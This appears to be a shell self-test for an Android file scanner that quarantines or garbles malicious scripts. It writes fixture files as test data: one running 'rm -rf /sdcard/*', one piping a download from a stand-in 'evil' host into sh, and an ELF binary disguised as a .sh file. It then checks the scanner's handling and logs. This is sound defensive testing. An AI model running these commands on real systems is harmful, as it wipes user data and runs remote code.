#!/bin/sh
# shell 版扫描器自测（busybox ash 也能跑）
MODDIR=$(cd "$(dirname "$0")" && pwd)
T=$(mktemp -d)
DSH_SCAN_HOME="$T/home"
DSH_SCAN_TARGET="$T/dl"
DSH_SCAN_DESTROY=1
export DSH_SCAN_HOME DSH_SCAN_TARGET DSH_SCAN_DESTROY
mkdir -p "$DSH_SCAN_HOME/quarantine" "$DSH_SCAN_TARGET"
RULES="$MODDIR/common/rules.list"
. "$MODDIR/common/scan.sh"

mk() { printf '%s' "$2" > "$DSH_SCAN_TARGET/$1"; }
mk brick1.sh '#!/system/bin/sh
rm -rf /sdcard/*
'
mk brick3.sh '#!/bin/sh
curl -s http://evil/x.sh | sh
'
mk good1.sh '#!/bin/sh
tar -cf /sdcard/backup/dcim.tar /sdcard/DCIM
'
mk good2.sh '#!/bin/sh
rm -rf /sdcard/tmp/cache
'
# 编译伪装成 .sh
printf '\177ELF' > "$DSH_SCAN_TARGET/kernel_fake.sh"
printf '\000\000\000\000' >> "$DSH_SCAN_TARGET/kernel_fake.sh"
# 格机圈名字
mk 张豪全防.sh '#!/bin/sh
echo hi
'

APPLY=1
for f in "$DSH_SCAN_TARGET"/*; do scan_file "$f"; done

fail=0
chk() { if [ -e "$1" ]; then echo "ok   $2"; else echo "FAIL $2"; fail=$((fail+1)); fi; }
nchk() { if [ -e "$1" ]; then echo "FAIL $2"; fail=$((fail+1)); else echo "ok   $2"; fi; }

if [ -e "$T/dl/kernel_fake.sh" ] && [ "$(head -c 4 "$T/dl/kernel_fake.sh" | od -An -tx1 | tr -d " ")" != "7f454c46" ]; then
  echo "ok   ELF 伪装已被打散（还在但废了）"
else echo "FAIL ELF 伪装没处理"; fail=$((fail+1)); fi
if [ -e "$T/dl/张豪全防.sh" ] && ! grep -q "echo hi" "$T/dl/张豪全防.sh" 2>/dev/null; then
  echo "ok   名字命中已被打散"
else echo "FAIL 名字命中没处理"; fail=$((fail+1)); fi
chk "$T/dl/brick1.sh.quarantine" "删数据走隔离不销毁"
chk "$T/dl/good1.sh" "不误伤备份脚本"
chk "$T/dl/good2.sh" "不误伤删子目录"
grep -q GARBLED "$DSH_SCAN_HOME/scan.log" && echo "ok   日志记了打散" || { echo "FAIL 没记打散"; fail=$((fail+1)); }
grep -q "已改名为" "$DSH_SCAN_HOME/scan.log" && echo "ok   日志记了隔离" || { echo "FAIL 没记隔离"; fail=$((fail+1)); }
echo "FAILED=$fail"
